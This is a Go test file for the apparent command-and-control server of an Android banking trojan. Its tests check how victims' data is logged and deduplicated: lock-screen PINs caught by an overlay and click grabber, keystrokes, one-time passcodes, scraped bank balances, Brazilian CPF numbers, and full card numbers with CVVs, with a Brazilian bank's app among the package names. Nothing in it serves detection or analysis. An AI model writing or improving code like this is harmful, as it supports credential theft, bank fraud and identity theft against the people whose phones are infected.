package main

import (
	"testing"
	"time"
)

func TestDuplicatePin(t *testing.T) {
	rec := func(at, rxAt string) []PinRecord {
		return []PinRecord{{At: at, RxAt: rxAt, Pin: "123456", Pkg: "com.android.systemui"}}
	}

	if duplicatePin(nil, "2026-12-01T12:00:00Z", "123456", "com.android.systemui") {
		t.Fatal("empty history must not be a duplicate")
	}
	// The overlay and the click grabber can flush the same code milliseconds apart.
	if !duplicatePin(rec("2026-12-01T12:00:01Z", "2026-12-01T12:00:01Z"), "2026-12-01T12:00:03Z", "123456", "com.android.systemui") {
		t.Fatal("same code within the window must be deduplicated")
	}
	// A wrong device clock must not hide a duplicate: the receive time decides.
	if !duplicatePin(rec("2026-12-01T11:59:00Z", "2026-12-01T12:00:03Z"), "2026-12-01T12:00:04Z", "123456", "com.android.systemui") {
		t.Fatal("device clock offset must not defeat dedupe")
	}
	// Records written before rx_at existed fall back to at.
	if !duplicatePin(rec("2026-12-01T12:00:03Z", ""), "2026-12-01T12:00:04Z", "123456", "com.android.systemui") {
		t.Fatal("legacy record must still deduplicate")
	}
	if duplicatePin(rec("2026-12-01T11:59:40Z", "2026-12-01T11:59:40Z"), "2026-12-01T12:00:00Z", "123456", "com.android.systemui") {
		t.Fatal("same code outside the window must be kept")
	}
	// Another code in between must not hide the duplicate.
	interleaved := []PinRecord{
		{At: "2026-12-01T12:00:02Z", RxAt: "2026-12-01T12:00:02Z", Pin: "0000", Pkg: "com.outro"},
		{At: "2026-12-01T12:00:01Z", RxAt: "2026-12-01T12:00:01Z", Pin: "123456", Pkg: "com.android.systemui"},
	}
	if !duplicatePin(interleaved, "2026-12-01T12:00:03Z", "123456", "com.android.systemui") {
		t.Fatal("interleaved code defeated dedupe")
	}
	if duplicatePin(rec("2026-12-01T12:00:00Z", "2026-12-01T12:00:00Z"), "2026-12-01T12:00:00Z", "654321", "com.android.systemui") {
		t.Fatal("different code must be kept")
	}
	if duplicatePin(rec("2026-12-01T12:00:00Z", "2026-12-01T12:00:00Z"), "2026-12-01T12:00:00Z", "123456", "com.itau") {
		t.Fatal("different package must be kept")
	}
	if duplicatePin([]PinRecord{{At: "not-a-time", Pin: "123456", Pkg: "com.android.systemui"}}, "2026-12-01T12:00:00Z", "123456", "com.android.systemui") {
		t.Fatal("unparsable stamps must fall back to keeping the record")
	}
}

// The pin handler stores both stamps: at is when the device flushed the code,
// rx_at is when the server received it.
func TestPinKeepsDeviceAndReceiveTimes(t *testing.T) {
	h := minimalHub("uid-1")
	callDeviceEvent(h, map[string]any{
		"event": "pin_grabbed", "pin": "1234", "pkg": "com.android.systemui",
		"ts": float64(1700000000000),
	})
	pins := h.devices["uid-1"].Pins
	if len(pins) != 1 {
		t.Fatalf("pins = %d", len(pins))
	}
	if pins[0].At != "2023-11-14T22:13:20Z" {
		t.Fatalf("at = %q", pins[0].At)
	}
	if pins[0].RxAt == "" || pins[0].RxAt == pins[0].At {
		t.Fatalf("rx_at = %q", pins[0].RxAt)
	}
}

func TestCapturesKeepDeviceAndReceiveTimes(t *testing.T) {
	t.Chdir(t.TempDir())
	uid := "uid-captures-" + time.Now().Format("150405.000000000")
	h := minimalHub(uid)
	h.leadArchive = NewLeadArchive()
	ts := float64(1700000000000)
	callDeviceEvent(h, map[string]any{
		"event": "keylog", "pkg": "com.x", "field": "pin", "text": "1", "ts": ts,
	})
	callDeviceEvent(h, map[string]any{
		"event": "otp_grabbed", "pkg": "com.x", "code": "1234", "field": "code", "ts": ts,
	})
	callDeviceEvent(h, map[string]any{
		"event": "bank_scraped", "pkg": "com.x", "ts": ts,
		"accounts": []any{map[string]any{"name": "conta", "balance": "10"}},
	})
	callDeviceEvent(h, map[string]any{
		"event": "lead_grab", "pkg": "com.x", "ts": ts,
		"fields": map[string]any{"cpf": "123"},
	})

	d := h.devices[uid]
	if len(d.Keylog) != 1 || len(d.Otps) != 1 || len(d.BankScrapes) != 1 {
		t.Fatalf("keylog=%d otps=%d banks=%d", len(d.Keylog), len(d.Otps), len(d.BankScrapes))
	}
	var leads []LeadRecord
	for i := 0; i < 50; i++ {
		if leads = h.leadArchive.Load(uid); len(leads) >= 1 {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	if len(leads) < 1 {
		t.Fatalf("leads = %d", len(leads))
	}
	for _, rec := range []struct{ at, rx string }{
		{d.Keylog[0].At, d.Keylog[0].RxAt},
		{d.Otps[0].At, d.Otps[0].RxAt},
		{d.BankScrapes[0].At, d.BankScrapes[0].RxAt},
		{leads[0].At, leads[0].RxAt},
	} {
		if rec.at != "2023-11-14T22:13:20Z" || rec.rx == "" || rec.rx == rec.at {
			t.Fatalf("at=%q rx=%q", rec.at, rec.rx)
		}
	}
}

func TestCardGrabKeepsReceiveTime(t *testing.T) {
	uid := "uid-card-" + time.Now().Format("150405.000000000")
	h := minimalHub(uid)
	callDeviceEvent(h, map[string]any{
		"event": "card_grab", "pkg": "com.x", "ts": float64(1700000000000),
		"cards": []any{map[string]any{"number": "4111111111111111", "expiry": "12/30", "cvv": "123"}},
	})
	d := h.devices[uid]
	if len(d.BankScrapes) != 1 {
		t.Fatalf("scrapes = %d", len(d.BankScrapes))
	}
	list := h.devices[uid].BankScrapes[0]
	if list.At != "2023-11-14T22:13:20Z" || list.RxAt == "" || list.RxAt == list.At {
		t.Fatalf("at=%q rx=%q", list.At, list.RxAt)
	}
}
